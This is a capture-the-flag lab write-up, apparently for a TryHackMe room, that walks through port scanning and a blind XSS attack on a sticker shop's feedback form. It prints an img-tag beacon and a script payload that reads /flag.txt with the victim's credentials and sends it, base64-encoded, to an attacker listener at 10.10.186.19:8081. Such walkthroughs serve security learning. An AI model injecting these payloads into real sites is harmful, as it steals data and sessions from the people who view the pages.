
# THM-The Sticker Shop

![image](https://github.com/user-attachments/assets/3b255cef-f143-4adb-b420-d2da221b3dce)

Can you gain access to the Sticker shops flag?

## Recon

Starting off with some simple port scanning we fine two open ports.  Port 22 is running an SSH server and port 8080 is running a Python Werkzeug server.

![Screenshot 2024-12-02 091119](https://github.com/user-attachments/assets/97092b55-07de-48c1-a1c2-fbc86d4eef3e)

Typing the IP address and port specification brings us to the sticker shop’s main page

![Screenshot 2024-12-02 091430](https://github.com/user-attachments/assets/768c0e5c-699a-4d3c-b0e7-db9975c799f5)

## Browsing the page

Your local sticker shop has finally developed its own webpage. They do not have too much experience regarding web development, so they decided to develop and host everything on the same computer that they use for browsing the internet and looking at customer feedback. Smart move!

Can you read the flag at **`http://10.10.157.20:8080/flag.txt`**?

when trying to access the Flag page we are met with a 401 Unauthorized error

![Screenshot 2024-12-02 091740](https://github.com/user-attachments/assets/b9bf89ae-6acd-427e-85d7-c93e37b5e07e)

when taking a step back to the main index page we find a Feedback button. We can use this for a XSS attack

![Screenshot 2024-12-02 091840](https://github.com/user-attachments/assets/db53c848-e2d6-438e-8057-cf063dfea1d5)

lets first see if we can a response.

```python
<img src='http://10.10.186.19:8081'>
```

![Screenshot 2024-12-02 092107](https://github.com/user-attachments/assets/a66bd81d-defa-4cc6-b84c-8ecbefd93cfd)

![Screenshot 2024-12-02 092219](https://github.com/user-attachments/assets/f5e763a9-a35b-4b99-b559-57a85a1dcf4f)

After getting a response lets use our XSS to focus for the flag.txt

```python
<script>
fetch("/flag.txt", {method:'GET',mode:'no-cors',credentials:'same-origin'})
  .then(response => response.text())
  .then(text => { 
    fetch('http://10.10.186.19:8081/' + btoa(text), {mode:'no-cors'}); 
  });
</script>
```

![Screenshot 2024-12-02 092258](https://github.com/user-attachments/assets/d4b9ffef-e84a-4062-b084-47fe77992466)

Checking the terminal again we will see that we have found a GET command.

![Screenshot 2024-12-02 092418](https://github.com/user-attachments/assets/2f529f80-203c-431f-a9ed-1581ed0c66c4)

Lets decipher the hash on the message.

![Screenshot 2024-12-02 092612](https://github.com/user-attachments/assets/7ddc307f-41ef-490e-842f-4af8f080c4c5)

Congrats you have now obtained the flag to the room!!!






































